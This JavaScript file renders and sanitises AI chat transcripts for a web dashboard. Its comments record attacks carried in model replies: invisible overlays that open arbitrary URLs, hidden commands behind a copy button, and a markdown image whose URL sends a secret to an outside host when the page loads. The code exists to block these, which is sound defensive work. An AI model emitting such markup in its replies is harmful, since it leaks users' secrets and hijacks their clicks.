// ---- transcript rendering ----------------------------------------------------------
// Fallback renderer (fenced code, inline code, bold) if the vendored libs failed to load.
function mdFallback(text) {
  const parts = String(text).split(/```/);

  return parts
    .map((part, index) =>
      index % 2
        ? `<pre><code>${esc(part.replace(/^\w*\n/, ''))}</code></pre>`
        : esc(part)
            .replace(/`([^`\n]+)`/g, '<code>$1</code>')
            .replace(/\*\*([^*\n]+)\*\*/g, '<b>$1</b>'),
    )
    .join('');
}

const hasMd = typeof marked !== 'undefined' && typeof DOMPurify !== 'undefined';

if (hasMd) marked.setOptions({ gfm: true, breaks: true });

// HTML's own elements, and the two it takes in whole. Any other name in angle brackets is a word of whoever wrote it, a
// `<sha>` or a `<run-id>` to be filled in, and is drawn as typed: the sanitiser takes a tag it does not know away.
const HTML_NAMES = new Set(
  'a abbr acronym address area article aside audio b base bdi bdo big blockquote body br button canvas caption center cite code col colgroup data datalist dd del details dfn dialog dir div dl dt em embed fieldset figcaption figure font footer form frame frameset h1 h2 h3 h4 h5 h6 head header hgroup hr html i iframe img input ins kbd label legend li link main map mark marquee math menu meta meter nav nobr noframes noscript object ol optgroup option output p param picture pre progress q rp rt ruby s samp script search section select slot small source span strike strong style sub summary sup svg table tbody td template textarea tfoot th thead time title tr track tt u ul var video wbr'.split(
    ' ',
  ),
);

const htmlName = name => HTML_NAMES.has(name.toLowerCase());

if (hasMd) {
  marked.use({
    tokenizer: {
      // alone on its line it would take the lines under it for HTML too: undefined is no HTML here, false marked's own way
      html(src) {
        const name = /^ {0,3}<\/?([a-z][^\s/>]*)/i.exec(src)?.[1];

        return name && !htmlName(name) ? undefined : false;
      },
    },
    renderer: {
      html: ({ text }) =>
        text.replace(/<(?=\/?([a-z][^\s/>]{0,40}))/gi, (mark, name) => (htmlName(name) ? mark : '&lt;')),
    },
  });
}

// Syntax highlighting. Optional like the other vendored libs — without it code blocks just stay
// plain. hljs escapes everything it emits, so its output can go in after DOMPurify has run.
const hasHl = typeof hljs !== 'undefined';
// Unlabelled fences are as often terminal output as code, and auto-detect on those guesses badly
// (~4x the cost of a known language, paid again for every message a chat is opened on). So: guess
// only for short blocks, and only among the languages that actually turn up here.
const AUTO_LANGS = ['bash', 'javascript', 'typescript', 'python', 'json', 'yaml', 'go', 'sql', 'diff', 'xml', 'css'];
const AUTO_MAX = 2000;

function highlight(root) {
  if (!hasHl) return;

  for (const code of root.querySelectorAll('pre > code')) {
    const src = code.textContent;

    if (!src.trim()) continue;
    const lang = (code.className.match(/language-([\w+#.-]+)/) || [])[1];

    try {
      const result =
        lang && hljs.getLanguage(lang)
          ? hljs.highlight(src, { language: lang, ignoreIllegals: true })
          : !lang && src.length < AUTO_MAX
            ? hljs.highlightAuto(src, AUTO_LANGS)
            : null;

      if (!result) continue;
      code.innerHTML = result.value;
      if (!lang && result.language) code.classList.add(`language-${result.language}`);
    } catch {
      // a grammar that gave up on this code: it stays plain text
    }
  }
}

const ABS_URL = /^([a-z][a-z0-9+.-]*:|\/\/|#)/i;
// What a reply's own HTML may not carry (2026-11-06). The board's handlers are delegated on #log by class, id and data-*
// (the lunch link's `.chalk .lgo[data-url]`, `.agcall[data-ag]`, `#webBtn` found by `$()`), and its CSS styles by them:
// a reply that borrowed `class="chalk"` + `class="lgo" id="tour" data-url="file:///…"` laid an invisible veil the size of
// the window over the chat, whose click had the app open any URL; a `class="vh"` hid a command its copy button copied.
// So no id, name, class (but a code block's language-*, kept after), data-*, nor what opens or hides on its own (dialog,
// open, popover, hidden), points at the page's ids (for, form, popovertarget) or paints a colour (font, color) — and
// its links are the web's, mail or a path (no tel:, no //host, no scheme the system hands to an app).
const MD_URI = /^(?:(?:https?|mailto):|(?![\\/]{2})[^a-z]|[a-z0-9+.-]+(?:[^a-z0-9+.:-]|$))/i;

const MD_PURIFY = {
  FORBID_TAGS: [
    'style',
    'form',
    'button',
    'textarea',
    'select',
    'video',
    'audio',
    'source',
    'track',
    'picture',
    'image',
    'feimage',
    'use',
    'dialog',
    'font',
    'svg', // both draw past their own box (2026-12-30): an SVG's link of one pixel took every press on the page
    'math',
  ],
  FORBID_ATTR: [
    'style',
    'srcset',
    'poster',
    'background',
    'id',
    'name',
    'open',
    'popover',
    'popovertarget',
    'popovertargetaction',
    'command',
    'commandfor',
    'hidden',
    'for',
    'form',
    'target',
    'autofocus',
    'accesskey',
    'color',
    'bgcolor',
    'face',
    'title', // its tooltip is the board's word for where a press goes (click.js)
    'xlink:href', // an SVG link's (2026-11-27): no handler of the board's reads it, and clicked it took the board's frame away
  ],
  ALLOW_DATA_ATTR: false,
  ALLOWED_URI_REGEXP: MD_URI,
};

/** MD_PURIFY, with the schemes plugins claim kept on links too (CLAIMS): made again when they change. */
const mdPurified = { schemes: '', config: MD_PURIFY };

function mdPurify() {
  const schemes = [...CLAIMS.keys()].sort().join('|');

  if (mdPurified.schemes !== schemes) {
    mdPurified.schemes = schemes;

    mdPurified.config = schemes
      ? {
          ...MD_PURIFY,
          ALLOWED_URI_REGEXP: new RegExp(
            MD_URI.source.replace('(?:https?|mailto):', `(?:https?|mailto|${schemes.replace(/[+.]/g, '\\$&')}):`),
            'i',
          ),
        }
      : MD_PURIFY;
  }

  return mdPurified.config;
}

// Full GFM via marked, sanitised by DOMPurify (replies may contain raw HTML). Relative links —
// Claude writes [file.ts:42](src/file.ts#L42) — are resolved against the session cwd and opened in the editor.
function md(text, cwd, heads = false) {
  if (!hasMd) return { html: mdFallback(text), cls: '' };
  let html;

  // No styles and no forms in a transcript (2026-10-03): a <style> after a word, or a style= on a block, restyled or
  // covered the whole board while the chat was open. Task lists keep their (disabled) checkboxes. Nor anything else
  // that fetches on sight (2026-10-14): DOMPurify keeps media, a srcset, a poster, a background, an SVG <image>.
  try {
    html = DOMPurify.sanitize(/** @type {string} */ (marked.parse(String(text ?? ''))), mdPurify()); // no extension makes it async
  } catch {
    return { html: mdFallback(text), cls: '' };
  }

  const tpl = document.createElement('template');

  tpl.innerHTML = html;

  // A class is the board's own word (2026-11-06): the code's language alone is kept, every other goes — see MD_PURIFY.
  for (const el of tpl.content.querySelectorAll('[class]')) {
    const keep =
      el.localName === 'code' ? [...el.classList].filter(className => /^language-[\w+#.-]+$/.test(className)) : [];

    if (keep.length) el.className = keep.join(' ');
    else el.removeAttribute('class');
  }

  // an input is a task's checkbox or nothing (type=image fetches its src); an SVG attribute's url() points inside the
  // message or nowhere (a fill, mask or clip-path at another document fetches it), and a CSS escape spells no url
  for (const el of tpl.content.querySelectorAll('input:not([type="checkbox"])')) el.remove();

  for (const el of tpl.content.querySelectorAll('svg, svg *')) {
    for (const attribute of [...el.attributes]) {
      if (/url\(\s*['"]?\s*[^\s'"#]|\\/i.test(attribute.value)) el.removeAttribute(attribute.name);
    }
  }

  // An image is fetched only if it is in the message itself (data:); one elsewhere is a link to it — a reply led to
  // write ![](https://somewhere/?q=<a secret>) had the board send the secret there on sight, which the drawer never did.
  for (const img of tpl.content.querySelectorAll('img')) {
    const src = img.getAttribute('src') || '';

    if (/^data:image\//i.test(src)) continue;
    const link = document.createElement('a');

    link.href = src;
    link.dataset.pic = src; // a document's own picture, beside it (file/views.js)
    link.textContent = `🖼 ${img.getAttribute('alt') || src}`;
    link.title = `An image, not loaded: ${src}`;
    img.replaceWith(link);
  }

  // A block is its words and nothing else: what HTML in it would hide (a closed details, a datalist) was typed by its
  // button and drawn nowhere. What is read, copied and typed is one text.
  for (const pre of tpl.content.querySelectorAll('pre')) {
    for (const br of pre.querySelectorAll('br')) br.replaceWith('\n');
    const code = pre.querySelector('code');
    const words = pre.textContent;

    (code || pre).textContent = words;
    if (code) pre.replaceChildren(code);
  }

  // the language as written, before the highlighter's guess at one that has none (blocks.js)
  for (const code of tpl.content.querySelectorAll('pre > code')) {
    code.parentElement.dataset.lang = (code.className.match(/language-([\w+#.-]+)/) || [])[1] || '';
  }

  highlight(tpl.content);

  for (const link of /** @type {NodeListOf<HTMLAnchorElement>} */ (tpl.content.querySelectorAll('a[href]'))) {
    const href = link.getAttribute('href') || '';

    // a heading's (2026-12-31): in a document, which goes to it (file/views.js); elsewhere there is none to go to, and a
    // press on it opened the board's own address
    if (href.startsWith('#')) {
      if (!heads) link.replaceWith(...link.childNodes);
      continue;
    }

    if (ABS_URL.test(href)) {
      link.target = '_blank';
      link.rel = 'noopener';
      continue;
    }

    const match = href.match(/^([^#?]+)(?:#L(\d+))?/);

    if (!match) continue;
    const abs = normPath(unURI(match[1].startsWith('/') ? match[1] : `${cwd || ''}/${match[1]}`)); // marked's href comes encoded; `..` resolved (2026-11-06)

    link.dataset.raw = href; // as written: Claude Code draws it after the link's words (term-read.js)
    link.setAttribute('href', fileUrl(abs, match[2]));
    link.title = `Open ${abs}${match[2] ? `:${match[2]}` : ''} in ${editor().name}`;
  }

  // Every block in a .codebox with its bar — the language, a copy button — and the long ones folded, always
  // (2026-09-28; a switch in the settings and a { } row per chat under ··· before). Claude Code cannot fold the code
  // it prints in the drawer — its only collapse is ctrl+o for tool output — so this is the rendered transcript's; a
  // folded block opens with a click on its summary.
  for (const pre of tpl.content.querySelectorAll('pre')) {
    const code = pre.querySelector('code');
    const lines = (code?.textContent || pre.textContent).replace(/\n$/, '').split('\n').length;
    const lang = (code?.className.match(/language-([\w+#.-]+)/) || [])[1] || '';
    const fold = lines > 6;
    const box = document.createElement('div');

    box.className = 'codebox';
    box.innerHTML = `<div class="cbar">${lang && !fold ? `<span class="lang">${esc(lang)}</span>` : ''}<button class="copy" type="button" title="Copy this block">copy</button></div>`;
    pre.replaceWith(box);
    box.append(pre);
    if (!fold) continue;
    const details = document.createElement('details');

    details.className = 'codefold';
    const sm = document.createElement('summary');

    sm.textContent = `${lang || 'code'} · ${lines} lines`;
    box.replaceWith(details);
    details.append(sm, box);
  }

  return { html: tpl.innerHTML, cls: 'md' };
}

/** How long a turn worked, as the footer says it: 12s, 4m 12s, 1h 05m. */
const workedFor = ms => {
  const seconds = Math.round(ms / 1000);

  return seconds < 60
    ? `${seconds}s`
    : seconds < 3600
      ? `${Math.floor(seconds / 60)}m ${seconds % 60}s`
      : `${Math.floor(seconds / 3600)}h ${String(Math.floor((seconds % 3600) / 60)).padStart(2, '0')}m`;
};

// Chats that talk (2026-10-31): a message from another chat is a third kind of row — neither yours nor Claude's —, its
// sender named and a click away; the SendMessage that sent one links to where it went; one still waiting for the chat's
// turn to end is at the log's foot, queued (renderPeerQueue). Its words are another Claude's, drawn as Claude's are.
const peerLink = (id, name, arrow = '') =>
  `<button type="button" class="peerlink" data-sid="${esc(id)}" title="${esc(`Open ${peerWho(id, name)}`)}">${arrow ? `<span aria-hidden="true">${arrow} </span>` : ''}${esc(peerWho(id, name))}</button>`;

const peerFrom = (entry, at) =>
  `<div class="who"><span class="pfrom"><span aria-hidden="true">← </span>from ${entry.fromId || entry.id ? peerLink(entry.fromId || entry.id, entry.name) : `<b>${esc(entry.name || (entry.agent ? 'an agent' : 'another chat'))}</b>`}</span>${entry.mode ? `<span class="pmode" title="the sender's permission mode">${esc(entry.mode)}</span>` : ''}${entry.verified === false ? '<span class="pmode" title="Claude Code could not tell which process sent it">unverified</span>' : ''}<span>${at}</span></div>`;

function peerHtml(entry) {
  const rendered = md(entry.text, state.sessions.get(state.current)?.cwd);
  const at = entry.ts ? new Date(entry.ts).toLocaleTimeString([], { hour: 'numeric', minute: '2-digit' }) : '';

  return `<div class="msg peer"${entry.ts ? ` data-ts="${esc(entry.ts)}"` : ''}><span class="vh">A message from ${entry.agent ? 'an agent of this chat' : 'another chat'}: </span>${peerFrom(entry, at)}<div class="bubble"><div class="text ${rendered.cls}">${rendered.html}</div></div></div>`;
}

const workedHtml = ms =>
  ms ? `<span class="worked" title="from your last word to this reply">worked for ${workedFor(ms)}</span>` : '';

/** How long a reply already drawn took, known since (sse.js). */
function logWorked(entry, ms) {
  entry.worked = ms;
  tvTurnsMemo.n = -1; // the timeline says it too

  $('#log')
    .querySelector(`:scope > .msg > .turnfoot > .tcopy[data-ts="${CSS.escape(entry.ts || '')}"]:last-child`)
    ?.after(htmlNodes(workedHtml(ms)));
}

/** `cont`: a word of Claude's after another in the same turn — no who-line again (2026-10-08). */
function entryHtml(entry, cont = false) {
  if (entry.kind === 'text') {
    const rendered = md(entry.text, state.sessions.get(state.current)?.cwd);
    const at = entry.ts ? new Date(entry.ts).toLocaleTimeString([], { hour: 'numeric', minute: '2-digit' }) : '';

    const foot =
      entry.turnEnd && entry.role === 'assistant'
        ? `<div class="turnfoot"><button class="tcopy" type="button" data-ts="${esc(entry.ts || '')}" title="Copy what Claude said this turn">${ICON.copy}<span>copy</span></button>${workedHtml(entry.worked)}</div>`
        : '';

    return `<div class="msg ${entry.role}${entry.look ? ' looks' : ''}${cont ? ' cont' : ''}"${entry.ts ? ` data-ts="${esc(entry.ts)}"` : ''}${cont && at ? ` title="${at}"` : ''}><div class="who"><span>${entry.look ? 'The board, in your words' : entry.role === 'user' ? 'You' : 'Claude'}</span><span>${at}</span></div><div class="bubble"><div class="text ${rendered.cls}">${rendered.html}</div></div>${entry.look ? `<div class="lookwhy">${esc(entry.look)}</div>` : ''}${foot}</div>`;
  }

  if (entry.kind === 'peer') return peerHtml(entry);

  if (entry.kind === 'tool_use') {
    return `<div class="tool"><i class="tst ${toolMark(entry.toolUseId)}" data-tu="${esc(entry.toolUseId || '')}" role="img" aria-label="${{ run: 'running', ok: 'done', err: 'failed' }[toolMark(entry.toolUseId)]}"></i><b${toolName(entry.name) !== entry.name ? ` title="${esc(entry.name)}"` : ''}>${esc(toolName(entry.name))}</b>${entry.toId ? peerLink(entry.toId, entry.to, '→') : ''}<span>${esc(entry.text)}</span></div>`;
  }

  if (entry.kind === 'tool_result') {
    return `<div class="tool ${entry.isError ? 'err' : ''}"><span>↳</span><span>${esc(entry.text || '(no output)')}</span></div>`;
  }

  if (entry.kind === 'interrupt' || entry.kind === 'compact') return `<div class="sysline">${esc(entry.text)}</div>`;
  return '';
}

function toolSummaryHtml(run) {
  const uses = run.filter(entry => entry.kind === 'tool_use');
  const errs = run.filter(entry => entry.kind === 'tool_result' && entry.isError).length;
  const byName = {};

  for (const call of uses) byName[toolName(call.name)] = (byName[toolName(call.name)] || 0) + 1;

  const label = Object.entries(byName)
    .sort((left, right) => right[1] - left[1])
    .map(([name, count]) => (count > 1 ? `${name} ×${count}` : name))
    .join(', ');

  const pending = uses.some(call => toolMark(call.toolUseId) === 'run'); // a call still out: the folded run says so too

  return `${pending ? '<i class="tst run" aria-hidden="true"></i>' : ''}${uses.length} tool call${uses.length === 1 ? '' : 's'} · ${esc(label)}${errs ? ` · <span class="err">${errs} error${errs > 1 ? 's' : ''}</span>` : ''}`;
}

const toolGroupHtml = run =>
  `<details class="toolgroup"><summary>${toolSummaryHtml(run)}</summary>${run.map(entry => entryHtml(entry)).join('')}</details>`;

/** An agent's call (2026-11-02): a line of its own, out of the fold, the way back to its transcript long after its row has left the
 *  card. An Agent call has it from the start and the result ties it (agCallTie); a forked Skill's call is a skill's line
 *  (skCallHtml, 2026-12-12), and its result, the first to say an agent was started, is the line. `said`: what the call says it is for. */
function agCallHtml(entry, said) {
  const agent = entry.agent;
  const who = agent?.name || entry.who;
  const words = agent?.asked || said || '';

  return `<button type="button" class="tool agcall" title="Its transcript, read-only, beside the chat" data-asked="${esc(who || words || 'An agent')}"${agent ? ` data-ag="${esc(agent.id)}"` : ' disabled'}><i class="tst ${toolMark(entry.toolUseId)}" data-tu="${esc(entry.toolUseId || '')}" aria-hidden="true"></i><b>${esc(who || 'Agent')}</b><span>${esc(words)}</span><span class="go">its transcript ›</span></button>`;
}

function agCallTie(el, entry) {
  if (entry.isError) el.title = entry.text || '';
  if (entry.isError || !entry.agent) return;
  el.dataset.ag = entry.agent.id;
  el.disabled = false;

  if (entry.agent.name) {
    el.querySelector('b').textContent = entry.agent.name;
    el.dataset.asked = entry.agent.name;
  }
}

// The transcript is appended to, not rewritten (2026-09-27): every `entries` event rebuilt the whole log — each
// markdown body through marked, DOMPurify and highlight.js, then linkify over every text node — several times a
// second while the open chat was clauding. Only what arrived is rendered now: a new entry is appended, and a run of
// tool calls still growing at the end has its new rows appended and its summary written again (2026-10-03; the whole
// <details> was drawn again on every push before, a turn's worth of rows parsed and linkified per push), its open
// state kept. Another chat, or another list (a fetch hands the page a new array), starts the log over.
const logView = {
  arr: null,
  n: 0,
  run: [],
  group: null,
  drawnRun: 0,
  agCalls: new Map(),
  skCalls: new Map(),
  lastWho: null,
  dayKey: '',
  atEnd: true, // it stands at its end, as the last scroll left it
  size: '', // the size it had then
};

// A chat's words are its own from the click on: the last chat's go at once, its name being the header's already, and
// until this one's come the log says so once that takes LOG_SAY_MS, and that it is still waiting after LOG_LONG_MS. One
// whose words did not come says why, with a way to ask again, never "No messages yet"; what the stream brings meanwhile
// goes under that line.
const logAsk = { asking: false, said: '', why: '', timers: [] };
const LOG_SAY_MS = 300;
const LOG_LONG_MS = 5000;

function logAsked(asking, why = '') {
  logAsk.timers.forEach(clearTimeout);
  Object.assign(logAsk, { asking, why, said: '', timers: [] });
}

/** The log emptied for a chat whose words are on their way. */
function logWaits() {
  const log = $('#log');

  const say = words => () => {
    logAsk.said = words;
    logEmptySay(log);
  };

  logAsked(true);
  state.entries = [];
  logView.arr = null;
  log.innerHTML = '';
  log.dataset.sid = '';

  logAsk.timers = [
    setTimeout(say('Reading this chat…'), LOG_SAY_MS),
    setTimeout(say('Still waiting for the board’s server…'), LOG_LONG_MS),
  ];
}

const logWhy = error =>
  error?.status ? error.message : 'the board’s server did not answer — it may be starting again';

/** The log's own line, where it has no words to show or lacks those before: none while there are. */
function logEmptySay(log) {
  const some = !!log.querySelector(':scope > :not(.empty, .slklast, .peerq, .presence, .lognew)');

  log.querySelector(':scope > .empty')?.remove();
  if (some && !logAsk.why) return;

  const ended = endedOf(state.sessions.get(state.current));

  const html = logAsk.why
    ? `<div class="empty${some ? ' part' : ''}" role="status"><p>${some ? 'What came before did not load' : 'This chat did not load'}: ${esc(logAsk.why)}</p><button type="button" class="btn" data-log="again">Try again</button></div>`
    : `<div class="empty" role="status">${logAsk.asking ? esc(logAsk.said) : ended ? endedHtml(ended.exited, ended.why) : 'No messages yet'}</div>`;

  log.insertAdjacentHTML('afterbegin', html);
}

$('#log').addEventListener('click', event => {
  if (/** @type {Element} */ (event.target).closest('[data-log="again"]')) openSession(state.current);
});

const REVEAL_GAP = 45;

function reveal(msg) {
  const parts = [...msg.querySelectorAll('.text > *, .turnfoot')].slice(0, 12);

  noteMotion(state.current, 'reveal', parts.length);

  parts.forEach((part, index) =>
    part.animate(
      [
        { opacity: 0, filter: 'blur(3px)', transform: 'translateY(4px)' },
        { opacity: 1, filter: 'blur(0)', transform: 'none' },
      ],
      { duration: 260, delay: 40 + index * REVEAL_GAP, easing: EASE_OUT, fill: 'backwards', id: 'reveal' },
    ),
  );
}

// A tool call's state, at its row's start (2026-10-11, GitHub Actions' steps): turning while its result has not come
// (still while the chat is not at work — #log.working, renderPresence), a dot once it has, a red cross for an error.
// `toolRes`: every result the open chat's entries hold, by the call it answers; a result arriving for a row already
// drawn sets its mark, with a pop.
const toolRes = new Map();
const toolMark = id => (!id || !toolRes.has(id) ? 'run' : toolRes.get(id) ? 'err' : 'ok');

const htmlNodes = html => {
  const template = document.createElement('template');

  template.innerHTML = html;
  linkify(template.content, state.current);
  refLinks(template.content, state.sessions.get(state.current));
  namedLinks(template.content, state.sessions.get(state.current));
  slackRows(template.content, state.sessions.get(state.current));
  return template.content;
};

/** Entries drawn after the ones before them — what of those a new one can join is logView's: the run of tool calls at
 *  the end, the agent and skill calls waiting on a result, the day, who spoke last. Each node goes to `add`. Says how
 *  many replies of Claude's were among them. */
function drawEntries(entries, add) {
  let replies = 0;

  const group = () => {
    // the trailing run of tool calls: its <details> made, or its new rows added and its summary redone
    const run = logView.run;

    if (!run.length || logView.drawnRun === run.length) return;

    if (!logView.group) {
      const frag = htmlNodes(toolGroupHtml(run));

      logView.group = frag.firstElementChild;
      add(frag);
    } else {
      logView.group.append(
        htmlNodes(
          run
            .slice(logView.drawnRun)
            .map(entry => entryHtml(entry))
            .join(''),
        ),
      );

      logView.group.querySelector(':scope > summary').innerHTML = toolSummaryHtml(run);
    }

    logView.drawnRun = run.length;
  };

  const runEnds = () => {
    group();
    logView.run = [];
    logView.group = null;
    logView.drawnRun = 0;
  };

  for (const entry of entries) {
    // a skill used (2026-12-12): Claude's call or your /name, a line of its own — its page a click away (skill-new.js)
    if ((entry.kind === 'tool_use' && entry.name === 'Skill') || entry.kind === 'skill') {
      runEnds();
      if (entry.toolUseId) logView.skCalls.set(entry.toolUseId, entry.args || '');
      add(htmlNodes(skCallHtml(entry)));
      continue;
    }

    if (entry.kind === 'tool_result' && logView.skCalls.has(entry.toolUseId) && !entry.agent) continue; // its "Launching skill" says nothing the line does not

    if (entry.kind === 'tool_use' && entry.name === 'Agent') {
      runEnds();
      const fragment = htmlNodes(agCallHtml(entry, entry.text));

      logView.agCalls.set(entry.toolUseId, fragment.firstElementChild);
      add(fragment);
      continue;
    }

    // a Slack message it drafted (2026-12-24): a box, its words yours to edit, copy and send (slack-draft.js)
    if (entry.kind === 'tool_use' && entry.draft && slackOn()) {
      runEnds();
      add(draftNode(entry));
      continue;
    }

    if (entry.kind === 'tool_result' && entry.draftTo && slackOn()) continue; // the box says where it is

    const call = entry.kind === 'tool_result' && logView.agCalls.get(entry.toolUseId);

    if (call) {
      agCallTie(call, entry);
      continue;
    }

    if (entry.kind === 'tool_result' && entry.agent) {
      const said =
        logView.run.find(earlier => earlier.toolUseId === entry.toolUseId)?.args ??
        logView.skCalls.get(entry.toolUseId); // a forked skill's words: its call is a line of its own

      runEnds();
      add(htmlNodes(agCallHtml(entry, said)));
      continue;
    }

    if (entry.kind === 'tool_use' || entry.kind === 'tool_result') {
      logView.run.push(entry);
      continue;
    }

    runEnds();

    // a line where the day changes, as the list has (2026-09-27, night): none for today's messages at the top, a
    // date where the transcript goes to another day, "today" where it comes back — by the date itself (2026-10-03: by
    // its label, and a chat open across midnight had no line between yesterday's words and today's)
    if ((entry.kind === 'text' || entry.kind === 'peer') && entry.ts) {
      const dayKey = new Date(entry.ts).toDateString();

      if (dayKey !== 'Invalid Date' && dayKey !== logView.dayKey) {
        logView.dayKey = dayKey;
        add(htmlNodes(`<div class="sysline day"><b>${dayOf(entry.ts)}</b></div>`));
      }
    }

    const cont = entry.kind === 'text' && entry.role === 'assistant' && logView.lastWho === 'assistant';

    add(htmlNodes(entryHtml(entry, cont)));
    if (entry.kind === 'text') logView.lastWho = entry.turnEnd ? null : entry.role;
    else if (entry.kind === 'interrupt' || entry.kind === 'compact' || entry.kind === 'peer') logView.lastWho = null; // a turn's end: the next word is a new turn's
    if (entry.kind === 'text' && entry.role === 'assistant') replies++;
  }

  group();
  return replies;
}

function renderLog() {
  const log = $('#log');

  const finding = findsLog(state.sessions.get(state.current)); // a match in sight stays there (2026-12-21)
  const stick = !finding && log.scrollHeight - log.scrollTop - log.clientHeight < 80;
  const resetting = logView.arr !== state.entries || logView.n > state.entries.length;

  // The same chat drawn again (a reconnect's fetch) keeps your place in it, and lights no pill for what you had read
  // (2026-10-03: thrown to the top, and "37 new replies" for the whole transcript).
  const keep =
    resetting && log.dataset.sid === (state.current || '') && !stick ? log.scrollHeight - log.scrollTop : null;

  if (resetting) {
    toolRes.clear();

    for (const entry of state.entries) {
      if (entry.kind === 'tool_result' && entry.toolUseId) toolRes.set(entry.toolUseId, !!entry.isError);
    }
  } else {
    for (const entry of state.entries.slice(logView.n)) {
      if (entry.kind === 'tool_result' && entry.toolUseId && !toolRes.has(entry.toolUseId)) {
        toolRes.set(entry.toolUseId, !!entry.isError);
        const mark = log.querySelector(`.tst[data-tu="${CSS.escape(entry.toolUseId)}"]`);

        if (mark) {
          mark.className = `tst ${toolMark(entry.toolUseId)}`;

          if (!REDUCED.matches) {
            mark.animate(
              [
                { scale: 0.2, opacity: 0 },
                { scale: 1, opacity: 1 },
              ],
              { duration: 320, easing: SPRING, id: 'tst' },
            );
          }
        }
      }
    }
  }

  if (resetting) {
    log.innerHTML = '';

    if (log.dataset.sid !== (state.current || '')) {
      log.dataset.sid = state.current || '';
      emit('chat:opened', state.current);
    }

    Object.assign(logView, {
      arr: state.entries,
      n: 0,
      run: [],
      group: null,
      drawnRun: 0,
      agCalls: new Map(),
      skCalls: new Map(),
      fresh: 0,
      dayKey: new Date().toDateString(),
      lastWho: null,
    });
  }

  // What comes while you read fades in (`.in`); the first fill stands still. New nodes go before the log's tail —
  // the presence line and the new-reply pill, which stay last.
  const live = logView.n > 0 && !log.hidden && !REDUCED.matches;
  const arrived = state.entries.length - logView.n;

  let replies = 0;
  const tail = log.querySelector(':scope > .slklast, :scope > .peerq, :scope > .presence, :scope > .lognew'); // once: per entry, it was a query over the whole log

  // …and a reply of Claude's that lands while you are at the end comes up part by part out of a slight blur (2026-10-11,
  // the agent apps' streaming text — the transcript has no stream, a reply arrives whole): its paragraphs, code and
  // lists, REVEAL_GAP apart, instead of the whole message fading in at once.
  const add = frag => {
    const kids = live ? [...frag.children] : [];

    for (const child of kids) if (!(stick && child.matches('.msg.assistant'))) child.classList.add('in');
    if (tail) log.insertBefore(frag, tail);
    else log.append(frag);
    if (stick) for (const child of kids) if (child.matches('.msg.assistant')) reveal(child);
  };

  replies += drawEntries(state.entries.slice(logView.n), add);
  logView.n = state.entries.length;
  if (live && arrived) noteMotion(state.current, 'msg', arrived);
  logEmptySay(log);
  logTop();
  foldRounds(); // a kept chat's rounds with nothing for you (keeps.js)

  renderPresence();

  if (stick) {
    log.scrollTop = log.scrollHeight;
    logView.atEnd = true; // no scroll says so of a chat the column holds whole
    logNew(0);
  } else if (keep !== null) log.scrollTop = log.scrollHeight - keep;
  else if (arrived && !resetting) {
    logView.fresh += replies;
    logNew(logView.fresh, arrived);
  }

  if (finding) findAgain();
  watchBlocks();
  tvSoon(); // the timeline reads the same entries
}

// faded in, it is a message as any: held, each kept an animation on, and all played again when the log was shown again
$('#log').addEventListener('animationend', event => {
  if (event.animationName === 'msgin') /** @type {Element} */ (event.target).classList.remove('in');
});

// The page has a long chat's last entries alone, and its top read as the chat's beginning: a line there says it is not,
// and a press brings the part before.
const LOG_TOP = 'This chat began earlier · Show what came before';

/** That line, there while something is missing over the oldest entry here: not while a chat just opened still fills. */
function logTop() {
  const log = $('#log');
  const line = log.querySelector(':scope > .logtop');
  const more = !!state.current && logOf.id === state.current && !logOf.rest && logFrom() > 0;

  if (more === !!line) return;
  const keep = log.scrollHeight - log.scrollTop;

  if (line) line.remove();
  else log.prepend(html2el(`<button type="button" class="sysline logtop">${LOG_TOP}</button>`));
  log.scrollTop = log.scrollHeight - keep;
}

$('#log').addEventListener('click', async event => {
  const line = /** @type {Element} */ (event.target).closest('.logtop');

  if (!line || line.ariaBusy === 'true') return;
  const from = logFrom();

  line.ariaBusy = 'true';
  line.textContent = 'Reading what came before…';
  await olderFill(Math.max(0, from - OLDER_DRAW));
  line.ariaBusy = 'false';
  line.textContent = logFrom() < from ? LOG_TOP : 'What came before did not load · Try again';
});

/** The entries before the oldest one drawn, put on top (2026-12-21, find/chat.js): what is in sight stays where it is. */
function logOlder(entries) {
  const log = $('#log');
  const top = log.querySelector(':scope > .logtop');
  const first = top ? top.nextElementSibling : log.firstElementChild;
  const tail = { ...logView };
  const keep = log.scrollHeight - log.scrollTop;
  const today = new Date().toDateString();
  const dated = state.entries.find(entry => (entry.kind === 'text' || entry.kind === 'peer') && entry.ts);
  const day = dated ? new Date(dated.ts).toDateString() : today;
  const dayLine = day === today ? null : log.querySelector(':scope > .sysline.day'); // the top's: today's words had none

  for (const entry of entries) {
    if (entry.kind === 'tool_result' && entry.toolUseId) toolRes.set(entry.toolUseId, !!entry.isError);
  }

  Object.assign(logView, { run: [], group: null, drawnRun: 0, lastWho: null, dayKey: today });
  drawEntries(entries, frag => log.insertBefore(frag, first));

  // where the two meet inside a turn of Claude's, its next word below goes on from the last one here
  const next = state.entries.find(entry => ['text', 'interrupt', 'compact', 'peer'].includes(entry.kind));

  if (logView.lastWho === 'assistant' && next?.kind === 'text' && next.role === 'assistant') {
    let el = first;

    while (el && !el.matches('.msg')) el = el.nextElementSibling;
    el?.classList.add('cont');
    el?.setAttribute('title', el.querySelector('.who > :last-child').textContent);
  }

  // where the two meet, the day said once
  if (day === logView.dayKey) dayLine?.remove();
  else if (dated && !dayLine) {
    log.insertBefore(htmlNodes(`<div class="sysline day"><b>${dayOf(dated.ts)}</b></div>`), first);
  }

  const { run, group, drawnRun, lastWho, dayKey } = tail;

  state.entries.unshift(...entries);
  Object.assign(logView, { run, group, drawnRun, lastWho, dayKey, n: logView.n + entries.length });
  logTop();
  foldRounds();
  log.scrollTop = log.scrollHeight - keep;
  watchBlocks();
  tvSoon();
}

// The pill at the log's foot (2026-09-27, night): what came while you were scrolled up — "new reply", "3 new
// replies", or "more below" for tool activity alone — sticky at the bottom of the window, the twin of the list's
// ends. A click scrolls to the end; reaching it yourself puts it away (the scroll listener). Made on first need,
// kept the last thing in the log.
function logNew(replies, arrived = 0) {
  const log = $('#log');
  let pill = log.querySelector(':scope > .lognew');

  if (!replies && !arrived) {
    pill?.classList.remove('on');
    logView.fresh = 0;
    return;
  }

  if (!pill) {
    pill = html2el(
      '<div class="lognew"><button type="button" title="Scroll to the end of the chat">↓ <b></b></button></div>',
    );

    pill.querySelector('button').onclick = () => {
      log.scrollTo({ top: log.scrollHeight, behavior: REDUCED.matches ? 'auto' : 'smooth' });
      logNew(0);
    };
  }

  pill.querySelector('b').textContent = replies
    ? replies === 1
      ? 'new reply'
      : `${replies} new replies`
    : 'more below';

